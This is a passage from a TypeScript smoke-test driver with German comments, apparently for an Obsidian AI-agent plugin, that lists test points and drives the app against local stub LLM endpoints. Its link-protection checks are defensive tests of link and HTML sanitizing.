  "102. Modellzeile: der Chat-Tab trägt genau eine Zeile des Kits als direktes Kind des Composers, ohne sichtbare Beschriftung („Koda“ steht im aria-label), mit Dropdown, Neu-laden-Knopf und Denk-Steuerung; die Kopfzeile ist weg",
  "103. Modellzeile: ein Wechsel im Dropdown ändert das gesendete Modell und das Modell der Zeile in den Einstellungen, „Automatisch“ stellt es zurück",
  "104. Modellzeile: ein Wechsel des Modells in den Einstellungen zeichnet das Dropdown nach",
  "105. Modellzeile: im Lauf gesperrt (Modell-Dropdown UND Denk-Dropdown), danach frei",
  "106. Linkschutz: im Strom und im Verlauf hat keiner der Links mit javascript:, data:, file:, obsidian: oder app: ein Ziel, ein [[javascript:…]]-Klick öffnet nichts und ein gewöhnlicher innerer Link schon",
  "107. Einstellungen: die Gruppe „Links and images in answers“ hat zwei Schalter, beide aus, und ein Umlegen schreibt die Einstellung (und zurück)",
  "99. Handpunkt 18 an der Naht: ohne vault-rag keine semantische Beschriftung; mit dem Stub ist sie da, und Koda traegt related_notes nie selbst (es kommt nur ueber einen Anbieter, Punkt 78)",
  "100. Gegenprobe Denkblock kopierbar nach der Antwort: lehnt die Zwischenablage den Schreibversuch ab, quittiert der Knopf nicht",
  "101. Gegenprobe Denkblock kopierbar während des Stroms: lehnt die Zwischenablage den Schreibversuch ab, quittiert der Knopf nicht",
  "125. Dateinamen aus dem Modell: write_note (create) und move_note bereinigen den neuen Namen und einen neuen Ordner im Pfad (Doppelpunkt, den Obsidian selbst ablehnt, und Fragezeichen) und melden den geschriebenen Pfad",
  "126. Gegenprobe Dateinamen: eine vorhandene Notiz mit „#“ im Namen bleibt anschreibbar (append) und umbenennbar, ihr Name wird nicht angefasst, und es entsteht keine bereinigte Zweitkopie",
  "127. Kopier-Knopf unter der fertigen Antwort: ein Klick legt den Markdown-Quelltext der Antwort in die Zwischenablage (genau einmal), quittiert mit is-copied und trägt ein aria-label",
  "128. Gegenprobe Kopier-Knopf unter der Antwort: lehnt die Zwischenablage den Schreibversuch ab, quittiert der Knopf nicht",
  "129. Redline-Kontrast im Bestätigungsdialog (replace): Löschung und Einfügung erreichen im Standardtheme hell und dunkel mindestens 4,5 zu 1 gegen den Dialoggrund",
  "130. Gegenprobe Redline-Kontrast: der rohe Akzent (var(--color-orange) bzw. var(--color-blue)) unterschreitet 4,5 zu 1 in mindestens einer der vier Kombinationen — die Messung kann also rot werden",
  "131. Markieren in der Antwort (Desktop): ein echter Dreifachklick auf den Absatz der fertigen Antwort markiert ihren Text (Selection gleich Absatz), user-select ist nicht none",
  "132. Gegenprobe Markieren: mit user-select none am Verlauf markiert derselbe Dreifachklick nichts von der Antwort — die Messung kann also rot werden",
  "133. Blatt wandert mit ungesendetem Eingabetext (Mobilgerät gemeldet, Blatt in der Schublade): der Text im Eingabefeld steht nach dem Wandern im Eingabefeld der neuen Ansicht",
  "134. Gegenprobe Entwurf: am Desktop bleibt dasselbe Blatt, der Text steht unverändert im selben Eingabefeld — die Messung von 133 kann also grün werden",
  "135. Blatt wandert während einer laufenden Antwort (Stub mit langsamem Strom): Stopp ist in der neuen Ansicht sichtbar, die Statuszeile zeigt den Lauf, der bisherige Antworttext steht sofort in der neuen Ansicht, weitere Stücke kommen dort an, am Ende steht die ganze Antwort dort und der Lauf ist frei",
  "136. Gegenprobe laufende Antwort: derselbe Lauf ohne Wandern (Desktop) endet mit der ganzen Antwort in der Ansicht — die Messung von 135 kann also grün werden",
  "137. Linkschutz-Härtung im Strom (code-kit 0.68.0, dom-guard 0.88.0): rohes HTML mit on*, ping, formaction, form, form-Attribut, commandfor, popovertarget und label-for, mitten im laufenden Strom in den Antwortbereich gesetzt, verliert diese Marker, der https-Link bleibt; Gegenprobe: dasselbe HTML außerhalb des Beobachters behält alle Marker",
  "138. Linkschutz-Härtung im Verlauf-Weg (renderMarkdownGuarded, wie renderLog): rohes HTML, das während des Renderns in den Container gesetzt wird, verliert dieselben Marker, der https-Link bleibt; Gegenprobe: dasselbe HTML außerhalb des Beobachters behält alle Marker",
  "139. Modellzeile mit Gruppen (obsidian-kit 0.87.0, Fake-Manager mit drei Endpunkten, Opt-in an): eine optgroup je Endpunkt, „Automatisch“ oben, ein nicht erreichbarer Endpunkt behält seine Gruppe mit gesperrtem Eintrag, ein Modell unter dem zweiten Endpunkt zu wählen schreibt Endpunkt UND Modell in die Wahl und das Dropdown zeigt es",
  "140. Gegenprobe Gruppen: derselbe Fake-Manager mit Opt-in aus — die Zeile ist eine flache Liste ohne optgroup (der Zweig „endpoints() leer“ trägt, die Gruppen aus 139 kamen also vom Manager)",
  "141. Modellzeile folgt der Einstellung (Selbst-Abo): die Wahl über saveSettings() (der Weg des Einstellungs-Tabs) zeichnet das Dropdown auf die neue Gruppe und das neue Modell, ohne dass jemand die Zeile anstößt",
  "142. read_image beschreibt (describeImage von image-to-markdown, Stub): das Text-Modell bekommt die Beschreibung mit Quelle statt des OCR-Texts; scheitert die Beschreibung, springt die Texterkennung ein",
  "143. Befehl context-add-folder oeffnet den Ordner-Dialog des Kits (pickFolder): Abbrechen traegt nichts ein, die Wahl des Ordners Notes traegt genau dessen Notizen in den Kontext ein",
  "144. Ersetzen (write_note) oeffnet „Aenderungen pruefen“ mit zwei Karten; mit der zweiten abgelehnt wird genau die erste geschrieben, „Gesicherte Laeufe“ holt den Stand davor zurueck",
  "145. „In der Notiz“: kein Dialog, die Notiz traegt Marken, im Live Preview ist nur der alte Text durchgestrichen",
  "146. Loeschen (delete_note) sichert den Stand: „Gesicherte Laeufe“ legt die Notiz wieder an",
  "147. Eingabe: mit „Enter sendet“ aus sendet erst Shift+Enter, und „Eingabe oben“ stellt das Eingabefeld ueber den Verlauf",
  "148. Notiz-Befehle bei fokussierter eigener Seitenleiste: „Staende dieser Datei“ oeffnet die Notiz des Hauptbereichs, „Gesicherte Laeufe“ ist da, „Aktive Notiz“ traegt sie ein",
  "149. Modellzeile mit nicht erreichbarem Endpunkt: der Grund der Warnung steht sichtbar als Text unter der Zeile (.okit-model-bar-hint .okit-status-label); mit erreichbarem Endpunkt ist die Zeile versteckt",
  "150. Werkzeugschritt im Verlauf: Ausgang, Werkzeug und Ziel statt des deutschen Texts fuers Modell",
  "151. Kontext-Tab: Abschnitt „History“ listet je Runde eine Zeile mit „Leave out“ und „Replace“",
  "152. Verlauf: Runde weglassen - nach „Apply“ geht weder Frage noch Antwort dieser Runde ans Modell, die andere Runde bleibt",
  "153. Verlauf: Runde durch eigenen Text ersetzen - der Text geht statt der Antwort ans Modell",
  "154. Verlauf: „Restore“ schickt wieder die urspruengliche Antwort",
  "155. Rollen: die Rolle aus dem gemeinsamen Ordner steht im Faehigkeiten-Tab zur Wahl und ihr Text geht mit der Anfrage ans Modell",
  "156. Rollen: der Skill der Rolle wird voll geladen",
  "157. Rollen: Schreiben in Skills/ des gemeinsamen Ordners fragt nach (auch im Koda-Ordner), daneben nicht",
  "158. Tab „Fähigkeiten“: der Gruppen-Schalter „alle Werkzeuge“ stellt jedes Werkzeug aus, „Rückgängig“ stellt den vorigen Stand her",
  "159. write_notes: ein Dialog mit drei Häkchen, vor dem Bestätigen liegt keine Notiz, die abgewählte wird nicht geschrieben",
  "160. Ordnerfreigabe: nach „Schreiben und Ordner freigeben“ fragt create im selben Ordner nicht, in einem anderen schon; im Tab „Fähigkeiten“ widerrufen, danach fragt Koda wieder",
  "161. Der Antworttext in der Seitenleiste ist markierbar (user-select „text“)",
  "162. Modellprofil: „Kontextfenster“ nennt Wert und Profil, mit dem Koda rechnet; ohne profileFor steht nur die feste Beschreibung",
  "163. Die Zeile „Ins Modellprofil übernehmen“ gibt es nur mit adoptProfile und eigenem Wert; der Knopf übergibt Modell und Wert",
  "164. Abgewählte offene Notiz: nach dem Umbenennen, „Bearbeiten“ und erneutem Senden steht ihr Text in keiner Anfrage ans Modell",
  "165. Im Modus „Alle Tabs“ abgewählte Notiz: nach dem Wechsel zu einer anderen Notiz, „Bearbeiten“ und Senden steht ihr Text in keiner Anfrage ans Modell",
  "166. Im Modus „Alle Tabs“ abgewählte Notiz: nach dem Wechsel zu einer anderen Notiz und der nächsten Frage steht ihr Text in keiner Anfrage ans Modell",
  "167. Vergangene Chats sind ab Werk an: ohne gespeicherten Wert bleiben 50 erhalten und „Open past chats…“ ist verfügbar, eine gespeicherte 0 bleibt 0",
  "168. Eine von Koda angelegte Canvas (write_note create) öffnet als Canvas und zeigt ihre Karten",
  "169. Eine von Koda angelegte Base öffnet als Base und führt die Notizen ihres Filters auf",
  "170. Eine kaputte Canvas und kaputtes YAML legt Koda nicht an, die Meldung nennt die Zeile",
  "171. Ersetzt Koda eine offene Canvas und eine offene Base, steht nach 5 s der neue Stand auf der Platte und in der Ansicht",
  "172. move_note: die Datei-Karte einer Canvas und ein Wikilink auf die Canvas zeigen danach auf den neuen Pfad",
  "173. Schreibfreigabe: das Anlege-Fenster zeigt vier Knöpfe innerhalb des Dialogs; nach „Ganzen Vault“ laufen Anlegen, Ersetzen und Verschieben in anderen Ordnern ohne Fenster, der Tab „Fähigkeiten“ nennt die Freigabe",
  "174. Schreibfreigabe: mit freigegebenem Vault zeigt delete_note weiter das Fenster, die Datei bleibt",
  "175. Schreibfreigabe: ein neues Gespräch beginnt ohne die Freigabe, das Anlegen fragt wieder",
  "176. Schreibfreigabe: ein Ordner aus den Einstellungen überlebt das Neuladen des Plugins, dort wird ohne Fenster ersetzt, daneben gefragt, der Tab „Fähigkeiten“ nennt ihn",
] as const;
const bilanz = createBilanz({ punkte: PUNKTE });
const { skipped, unmeasured, abschluss } = bilanz;
/** Ordner fuer die Bilder zum Ansehen (kein Messpunkt): `--bilder <ordner>` (so ruft `messlauf.sh` mit `BILDER`), ersatzweise `KODA_BILDER`; leer = keine. */
let bilderOrdner = "";

/**
 * Aufzeichnung eines gemessenen Punkts. Zwei Konventionen des alten Treibers werden hier auf die
 * vier Zustaende (CORE-TEST-19) abgebildet, damit sie nirgends als gruen oder rot durchgehen:
 *   - „uebersprungen — …“ mit passed = true (ein echtes Plugin oder ein Rest eines abgebrochenen Laufs
 *     steht dem Stub im Weg): der Gegenstand wurde NICHT erreicht → nichts gemessen.
 *   - „Abbruch: …“ mit passed = false (eine Ausnahme im Messpfad): ebenfalls nichts gemessen, nicht rot.
 */
function record(name: (typeof PUNKTE)[number], passed: boolean, detail = ""): void {
  if (passed && detail.startsWith("uebersprungen")) unmeasured(name, detail);
  else if (!passed && detail.startsWith("Abbruch:")) unmeasured(name, detail);
  else bilanz.record(name, passed, detail);
}

interface Settings {
  endpoints: { url: string; model?: string; apiKey?: string }[];
  timeoutSec: number;
  /** Pruefpunkt 13 setzt das Modell voruebergehend auf einen Always-on-Namen. */
  model: string;
  suppressThinking: boolean;
}

/**
 * Ein erreichbarer Endpunkt, den der Treiber selbst mitbringt.
 *
 * Warum nicht einfach den konfigurierten nehmen: der Freeze vom 2026-08-06 trat beim
 * **funktionierenden** Endpunkt auf — gegen einen toten schlaegt die Probe zu frueh fehl
 * und der Defekt bleibt unsichtbar. Die erste Fassung dieses Treibers klickte gegen einen
 * toten Port und meldete deshalb 6/6 gruen, obwohl die Freeze-Version eingebaut war
 * (gemessen 2026-08-07 in der Gegenprobe). Ein eigener Server macht den Pruefpunkt
 * unabhaengig davon, ob gerade ein LLM-Server laeuft.
 *
 * `requestUrl` umgeht CORS, deshalb genuegen hier nackte JSON-Antworten.
 */
async function startFakeEndpoint(
  wunschPort = 0,
  // Nur fuer Pruefpunkt 40: eine kanonische OpenAI-SSE-Antwort auf POST /v1/chat/completions,
  // mit finish_reason "length" — der Rest bleibt unveraendert (Verbindungsprobe, /v1/models).
  // Fuer Pruefpunkt 50 statt dessen `errorBody`: HTTP 200 mit einem JSON-Fehler im Koerper
  // (LM Studio meldet z. B. „model not loaded“ so) — der Kit-Client liest ihn als Fehler.
  chatStub?: { content: string; finishReason: string; errorBody?: string },
): Promise<{ url: string; port: number; close: () => Promise<void> }> {
  // Seit Welle 20 der zentrale Stub (`tools/obsidian-cdp/llm-stub.ts`); CORS ist an (Preflight 204), die
  // Pfade sind streng (alles ausser GET /v1/models und POST /v1/chat/completions antwortet 404).
  const fehler = chatStub?.errorBody === undefined
    ? undefined
    : (JSON.parse(chatStub.errorBody) as { error?: { message?: string } }).error?.message;
  const stub = await startLlmStub({
    port: wunschPort,
    models: ["smoke-model"],
    standard: fehler !== undefined
      ? { fehler, fehlerAls200: true, fehlerForm: "objekt" }
      : chatStub !== undefined
        ? { text: chatStub.content, finishReason: chatStub.finishReason }
        : "Stub-Antwort",
  });
  // `close()` gibt ein Promise: Punkt 19 startet denselben Port wieder und braucht die
  // Zusage, dass er wirklich frei ist.
  return { url: stub.url, port: stub.port, close: () => stub.stop() };
}

/** Eine SSE-Antwort je Anfrage, vom Test geschrieben: `respond(body, n)` sieht die Anfrage (als
 *  JSON) und ihre Nummer und liefert Text, einen Tool-Call oder einen HTTP-Fehler. Jede Anfrage
 *  landet in `bodies` — Punkte 55-58 messen damit, WAS Koda auf den Draht schickt (Bild-Parts im
 *  Tool-Ergebnis, Werkzeugliste), nicht nur, was ankommt. Kein Modell noetig. */
interface ScriptedReply { status?: number; content?: string; toolCall?: { name: string; args: string }; errorMessage?: string }
type ScriptedBody = { messages: { role: string; content: unknown }[]; tools?: { function: { name: string } }[] };
async function startScriptedEndpoint(
  respond: (body: ScriptedBody, n: number) => ScriptedReply,
): Promise<{ url: string; bodies: ScriptedBody[]; authHeaders: string[]; close: () => Promise<void> }> {
  const stub = await startLlmStub({
    models: ["smoke-model"],
    antwort: (anfrage, n) => {
      const r = respond(anfrage.json as ScriptedBody, n);
      if (r.status !== undefined && r.status >= 400) return { status: r.status, fehler: r.errorMessage ?? "Fehler" };
      if (r.toolCall !== undefined) return { toolCalls: [{ name: r.toolCall.name, arguments: r.toolCall.args }] };
      return { text: r.content ?? "" };
    },
  });
  const chat = () => stub.anfragen().filter((a) => a.route === "chat");
  return {
    url: stub.url,
    get bodies() { return chat().map((a) => a.json as ScriptedBody); },
    get authHeaders() { return chat().map((a) => String(a.header.authorization ?? "")); },
    close: () => stub.stop(),
  };
}

/**
 * Wie `pollUntil`, nur auf ZWEI Fenstern zugleich — fuer Punkt 18: die Settings-Bruecke hat
 * kein `window.app` (s. Kopfkommentar von `attachTo`), also ist von hier aus nicht sicher
 * entschieden, ob das Vorschau-Modal im Haupt- oder im Einstellungsfenster entsteht. Statt
 * das zu raten, wird auf beiden gepollt; welches zuerst liefert, gewinnt — `from` haelt fest,
 * welches das war, fuer den Detailtext und zum gezielten Schliessen danach.
 */
async function pollEither<T>(
  a: Cdp,
  b: Cdp,
  expression: string,
  timeoutMs = 8000,
  stepMs = 500,
): Promise<{ value: T; from: "a" | "b" } | null> {
  const deadline = Date.now() + timeoutMs;
  while (Date.now() < deadline) {
    const va = await a.evaluate<T | null>(expression);
    if (va) return { value: va, from: "a" };
    const vb = await b.evaluate<T | null>(expression);
    if (vb) return { value: vb, from: "b" };
    await new Promise((resolve) => setTimeout(resolve, stepMs));
  }
  return null;
}

/** Die Einstellungsseite ist seit obsidian-kit 0.136.0 eine Übersicht mit sieben Unterseiten (Kit `settings-overview`): ein Punkt öffnet
 *  zuerst die Seite, auf der sein Gegenstand steht. Namen EN und DE, damit der Lauf in beiden Oberflächensprachen geht. */
const SEITEN = {
  agent: ["Agent"],
  chat: ["Chat"],
  context: ["Context", "Kontext"],
  storage: ["Storage", "Ablage"],
  appearance: ["Appearance", "Darstellung"],
  connection: ["Connection", "Verbindung"],
  advanced: ["Advanced", "Erweitert"],
} as const;

/** Zurück auf die Übersicht; steht sie schon da, geschieht nichts. */
async function zurUebersicht(settings: Cdp): Promise<void> {
  await settings.evaluate(`
    document.querySelector(".modal-setting-back-button")?.click();
    // Ein Punkt, der die Einstellungen neu lädt, fällt auf die Vorgabe „jump“ zurück: dann ohne Übersicht.
    const host = window.app ?? window.opener?.app; // das Einstellungsfenster hat kein eigenes app
    const p = host?.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
    if (p && p.settings.settingsLayout !== "pages") {
      p.settings.settingsLayout = "pages";
      await p.saveSettings();
      host.setting.openTabById(${JSON.stringify(PLUGIN_ID)});
    }
    return true;
  `);
  await pollUntil<boolean>(settings, `return document.querySelector(".setting-item.mod-navigable") ? true : null;`, 8000);
}

/** Öffnet eine Unterseite von der Übersicht aus. Wirft, wenn der Eintrag fehlt: ein Punkt auf der falschen Seite meldete sonst „nicht gefunden“. */
async function oeffneSeite(settings: Cdp, seite: keyof typeof SEITEN): Promise<void> {
  await zurUebersicht(settings);
  const geklickt = await settings.evaluate<boolean>(`
    const namen = ${JSON.stringify(SEITEN[seite])};
    const eintrag = [...document.querySelectorAll(".setting-item.mod-navigable")].find((e) => namen.includes(e.querySelector(".setting-item-name")?.textContent?.trim() ?? ""));
    eintrag?.click();
    return !!eintrag;
  `);
  if (!geklickt) throw new Error(`Unterseite „${seite}“ nicht in der Übersicht`);
  await pollUntil<boolean>(settings, `return document.querySelector(".modal-setting-back-button") && !document.querySelector(".setting-item.mod-navigable") ? true : null;`, 8000);
}

/** Alle Zeilennamen aller Unterseiten: für Aussagen über „die Einstellungen“ im Ganzen. */
async function alleZeilennamen(settings: Cdp): Promise<string[]> {
  const namen: string[] = [];
  for (const seite of Object.keys(SEITEN) as (keyof typeof SEITEN)[]) {
    await oeffneSeite(settings, seite);
    namen.push(...(await settings.evaluate<string[]>(`return [...document.querySelectorAll(".setting-item-name")].map((e) => e.textContent.trim()).filter(Boolean);`)));
  }
  return namen;
}

/**
 * Staging-Vault aus dem getrackten Fixture herstellen (`--setup`).
 *
 * Der Vault ist Wegwerfware: sein Inhalt kommt vollstaendig aus `docs/images/fixture/`.
 * Geht er verloren, ist der naechste Lauf trotzdem reproduzierbar — das ist der Unterschied
 * zu dem von Hand angelegten Vault, den dieser Treiber bis zum 2026-09-01 vorausgesetzt hat.
 *
 * Plugin-Einstellungen schreibt `--setup` bewusst KEINE: `buildVault` entfernt `data.json`,
 * und die Auslieferungs-Defaults bringen den Endpunkt `http://127.0.0.1:1234` bereits mit
 * (`DEFAULT_SETTINGS` in src/vendor/kit-app/koda-agent/core/settings-types.ts). Der Lauf misst damit den Zustand einer
 * frischen Installation und nicht den einer nachgepflegten Konfiguration.
 */
function setup(): void {
  const vaultDir = stagingVaultDir(REPO_NAME);
  const log = buildVault({
    repoRoot: REPO_ROOT,
    vaultDir,
    fixtureDir: FIXTURE_DIR,
    pluginId: PLUGIN_ID,
  });
  console.log(`Staging-Vault: ${vaultDir}`);
  for (const zeile of log) console.log(`  ${zeile}`);
  console.log(
    "\nZweitinstanz starten (eigenes Profil, eigener Port, Vault in obsidian.json eintragen: Rezept im\n" +
      "Dateikopf), dann:\n" +
      `  npm run smoke:gui -- --port <PORT> --vault ${REPO_NAME}`,
  );
}

async function main(): Promise<void> {
  const args = parseArgs(process.argv.slice(2));
  lehneLaunchAb(args, "koda-agent");
  bilderOrdner = args.value("bilder") ?? process.env["KODA_BILDER"] ?? "";
  if (args.has("setup")) {
    setup();
    return;
  }
  const port = Number(args.value("port"));
  if (!Number.isInteger(port) || port < 1024 || port > 65535) {
    throw new Error("--port <1024-65535> ist Pflicht (kein Standardport: 9222 gehoert der regulaeren Instanz). Beispiel: npm run smoke:gui -- --port <PORT> --vault koda-agent");
  }
  const vault = args.value("vault") ?? REPO_NAME;

  console.log(`Smoke koda-agent — Obsidian auf Port ${port}`);
  // `attachTo` unterscheidet Haupt- und Einstellungen-Fenster an der Sache (nur das
  // Hauptfenster traegt einen Workspace), nicht am lokalisierten Fenstertitel.
  const cdp = await attachTo("workspace", port, vault);
  if (!cdp) {
    throw new Error(
      `Kein Obsidian-Hauptfenster auf Port ${port}` +
        (vault ? ` fuer Vault „${vault}"` : "") +
        ". Laeuft Obsidian mit --remote-debugging-port? (siehe Kopfkommentar)",
    );
  }
  // Plugin neu laden, BEVOR irgendetwas gemessen wird. Obsidian haelt `main.js` im
  // Speicher: ein frisch deploytes Bundle wirkt erst nach einem Neuladen, und ein
  // Datei-Vergleich Repo↔Vault ist dabei GRUEN — die Dateien stimmen ja ueberein, nur
  // laeuft der Code von vorhin. Gemessen am 2026-09-04: der ensureParents-Fix zu Punkt 24
  // war deployt und der Punkt blieb mit identischer Fehlermeldung rot; ohne diese Zeile
  // sieht ein wirkungsloser Fix aus wie ein falscher Fix, und man sucht am falschen Ende.
  // (LESSONS 2026-09-03/calendar-notes; koda-agent stand dort namentlich als eines von
  // fuenf Repos ohne Reload.)
  // Vertrauensdialog, Restricted Mode, Plugin laden (frisches Profil): zentrale Bruecke.
  const instanz = await bereiteInstanzVor(cdp, { pluginIds: [PLUGIN_ID], nurVault: REPO_NAME, sprache: "en" });
  await cdp.evaluate(`
    await app.plugins.disablePlugin(${JSON.stringify(PLUGIN_ID)});
    await app.plugins.enablePlugin(${JSON.stringify(PLUGIN_ID)});
    // Die Unterseiten-Punkte messen den Aufbau „pages“; die Vorgabe seit Welle 50 ist das Sprungmenü.
    const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
    p.settings.settingsLayout = "pages";
    await p.saveSettings();
    return true;
  `);
  // Seit dem Kit mit Sprungmenü ist „jump“ die Vorgabe der Einstellungsseite; die Punkte fahren die Unterseiten („pages“).
  await cdp.evaluate(`const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]; p.settings.settingsLayout = "pages"; await p.saveSettings(); return true;`);

  // Ausserhalb des try, damit das `finally` sie auch nach einem Abbruch mitten im Lauf
  // zurueckschreiben kann — sonst bliebe der Vault mit toten Endpunkten stehen.
  const herkunftsWarnungen: string[] = [];
  let previous: Settings | null = null;
  let fake: { url: string; port: number; close: () => Promise<void> } | null = null;
  let zustand: { schliesse(): Promise<void> } | null = null;
  // Gibt die Einstellungen zurueck, wie der Lauf sie vorgefunden hat. Idempotent und ohne Warten: sie laeuft im
  // Normalweg (`finally`) und nach Ctrl-C (Abbruch-Modul, hoechstens eine Sekunde).
  const stelleZurueck = async (): Promise<void> => {
    if (previous === null) return;
    await cdp
      .evaluate(
        `
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        p.settings.endpoints = ${JSON.stringify(previous.endpoints)};
        p.settings.timeoutSec = ${JSON.stringify(previous.timeoutSec)};
        p.settings.suppressThinking = ${JSON.stringify(previous.suppressThinking)};
        await p.saveSettings();
        await p.newChat();
        return true;
      `,
      )
      .catch(() => undefined);
    await schliesseEinstellungen(cdp).catch(() => undefined);
  };

  try {
    // Ohne Fokus drosselt Chromium den Renderer. `Page.bringToFront` allein genuegt auf
    // macOS NICHT: es holt das Fenster innerhalb der App nach vorn, nicht die App nach
    // vorn. Im Hintergrund bleibt das DOM leer, obwohl die App-API den Zustand korrekt
    // meldet — man debuggt dann ein Phantom. `requireVisible` holt das Fenster selbst
    // nach vorn und bricht mit Handlungsanweisung ab, wenn das nicht reicht.
    await requireVisible(cdp);

    const vaultName = await cdp.evaluate<string>(`return window.app?.appId ? app.vault.getName() : "";`);
    if (!vaultName) throw new Error("Obsidians `app` ist im Renderer nicht erreichbar.");
    console.log(`Vault: ${vaultName}\n`);

    // Build-Herkunft VOR jeder Messung (CORE-TEST-02 g): ein gruener Lauf gegen einen Store-Build oder
    // einen veralteten Deploy ist schlimmer als keiner, weil er nicht untersucht wird — `manifest.version`
    // ist fuer Store- und Repo-Build identisch. Bricht bei „fehlt“/„store-installiert“/„fremd“ ab; bei
    // „ungeklaert“ landet die Warnung in der Abschlusszeile.
    const vaultInfo = await cdp.evaluate<{ basePath: string; configDir: string }>(`return { basePath: app.vault.adapter.basePath, configDir: app.vault.configDir };`);
    requireEigenerBuild(
      join(vaultInfo.basePath, vaultInfo.configDir, "plugins", PLUGIN_ID, "main.js"),
      join(REPO_ROOT, "main.js"),
      (meldung) => { herkunftsWarnungen.push(meldung); console.warn(meldung); },
    );

    // --- 1. Plugin ist aktiv ------------------------------------------------
    const plugin = await cdp.evaluate<{ ok: boolean; version?: string }>(`
      const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
      return p ? { ok: true, version: p.manifest.version } : { ok: false };
    `);
    if (!plugin.ok) throw new Error(`Plugin ${PLUGIN_ID} ist nicht aktiv — ${instanz.hinweis}. Ggf. erst deployen.`);
    record("1. Plugin ist aktiv", true, `Version ${plugin.version}`);

    // --- 1b. Retrieval-Andockung an vault-rag -------------------------------
    // Geprueft wird die NAHT, nicht die Suche: liegt vault-rags Vertrag in der Form vor,
    // gegen die Koda gebaut ist? Das entscheidet, ob die semantische Suche und die Nachbarn im
    // Kontext moeglich sind (`status().indexed`) — und es ist der Teil, der ohne eine echte
    // Modell-Antwort pruefbar ist. Der Aufruf laeuft ueber CDP im Renderer, also exakt auf
    // dem Weg, den Kodas `readRetrievalApi` nimmt.
    //
    // Was dieser Punkt NICHT zeigt: dass Koda die API im Gespraech tatsaechlich benutzt.
    // Dafuer braeuchte es eine Modell-Antwort (>90 s stumm, nicht deterministisch) — das
    // bleiben die Handpunkte 14–18 in docs/SMOKE.md. Fehlt vault-rag ganz, ist dieser
    // Punkt kein Defekt: dann meldet er „nicht installiert" und bleibt gruen, weil die
    // weiche Kopplung genau das vorsieht.
    const retrieval = await cdp.evaluate<{
      installed: boolean; version?: unknown; keys?: string[];
      indexed?: boolean; noteCount?: number; usable?: boolean;
    }>(`
      const rag = app.plugins.plugins["vault-retrieval"];
      if (!rag || !rag.api) return { installed: false };
      const api = rag.api;
      const st = api.status();
      return {
        installed: true,
        version: api.apiVersion,
        keys: Object.keys(api).sort(),
        indexed: st.indexed,
        noteCount: st.noteCount,
        // Genau die Pruefung aus src/vendor/kit-app/koda-agent/obsidian/retrieval.ts — Version UND Form.
        usable: api.apiVersion === 1
          && typeof api.status === "function"
          && typeof api.search === "function"
          && typeof api.related === "function",
      };
    `);
    if (!retrieval.installed) {
      // Nicht anwendbar in dieser Lage (weiche Kopplung: Koda laeuft ohne vault-rag), kein Gegenstand verfehlt.
      skipped("1b. Retrieval-Andockung", "vault-retrieval nicht installiert — Koda laeuft ohne (weiche Kopplung)");
    } else {
      record(
        "1b. Retrieval-Andockung",
        retrieval.usable === true && retrieval.indexed === true,
        `apiVersion ${String(retrieval.version)} · ${retrieval.keys?.join(", ") ?? "?"} · indexed=${String(retrieval.indexed)} · ${String(retrieval.noteCount)} Notizen`,
      );
    }

    // --- 1c. Frontmatter-Naht (Grundlage von list_notes) --------------------
    // Geprueft wird NICHT list_notes selbst (VaultTools haengt nicht am Plugin-Objekt),
    // sondern die Fremd-API darunter: liefert metadataCache ein Objekt in der Form, gegen
    // die `pickFields` gebaut ist? Faellt Obsidian hier je auf eine andere Form, faellt
    // dieser Punkt — und nicht erst der Nutzer im Gespraech.
    //
    // Bewusst NICHT geprueft wird, ob jeder Feldwert flach ist (kein verschachteltes
    // Objekt): am 2026-08-14 gegen den Arbeits-Vault gemessen enthaelt der reale Vault legitime
    // verschachtelte Frontmatter-Werte (`limits: {...}` in vault-crews-Teams,
    // `fields: {...}` in `einem Blueprint-Ordner`) — und
    // `formatFieldValue` (list.ts) behandelt das explizit als Erwartungsfall, nicht als
    // Fehler: jeder Nicht-Array-Objektwert wird zu `{…}` gerendert. Eine Flachheits-Pflicht
    // wuerde also etwas Strengeres pruefen, als `pickFields` tatsaechlich braucht, und
    // waere auf diesem Vault dauerhaft rot, ohne dass etwas kaputt ist. Die echte Naht ist:
    // kommt `frontmatter` ueberhaupt als ueber `fm[feld]` indizierbares Objekt zurueck
    // (Record<string, unknown>, kein Array, kein Skalar)?
    const fmSeam = await cdp.evaluate<{ notes: number; withFm: number; sample?: string[]; recordShaped?: boolean }>(`
      const files = app.vault.getMarkdownFiles();
      let withFm = 0, sample = null, recordShaped = true;
      for (const f of files) {
        const fm = app.metadataCache.getFileCache(f)?.frontmatter;
        if (!fm) continue;
        withFm++;
        if (sample === null) sample = Object.keys(fm).slice(0, 5);
        if (typeof fm !== "object" || fm === null || Array.isArray(fm)) recordShaped = false;
      }
      return { notes: files.length, withFm, sample: sample ?? [], recordShaped };
    `);
    record(
      "1c. Frontmatter-Naht",
      fmSeam.withFm > 0 && fmSeam.recordShaped === true,
      `${fmSeam.withFm} von ${fmSeam.notes} Notizen mit Frontmatter · Beispielfelder: ${fmSeam.sample?.join(", ") ?? "—"}`,
    );

    // Vorwerte sichern, bevor irgendetwas veraendert wird.
    previous = await cdp.evaluate<Settings>(`
      const s = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].settings;
      return { endpoints: JSON.parse(JSON.stringify(s.endpoints)), timeoutSec: s.timeoutSec, suppressThinking: s.suppressThinking };
    `);
    // Vor der ersten Mutation anmelden: ab hier raeumt Ctrl-C die Einstellungen zurueck.
    zustand = beimAbbruch(stelleZurueck, "Einstellungen zurueckschreiben");

    // --- 2. Die Sidebar oeffnet und ist bedienbar ---------------------------
    // Mutation (Command feuern) und Wartephase (auf gerenderte View pollen) sind
    // getrennt: `Cdp.send` bricht nach 30 s ab, `pollUntil` fragt stattdessen
    // wiederholt in eigenen, kurzen `Runtime.evaluate`-Aufrufen von der Node-Seite nach.
    await cdp.evaluate(`
      await app.commands.executeCommandById(${JSON.stringify(`${PLUGIN_ID}:open`)});
      return true;
    `);
    const view = await pollUntil<{
      leaves: number; input: boolean; buttons: string[]; cta: boolean;
      actions: { label: string; sichtbar: boolean; hoehe: number; gesperrt: boolean }[];
      inSidebar: boolean; hasThink: boolean; hasNewChat: boolean; status: boolean;
    }>(
      cdp,
      `
        const leaves = app.workspace.getLeavesOfType(${JSON.stringify(VIEW_TYPE)});
        const el = leaves[0]?.view?.containerEl;
        if (!el) return null;
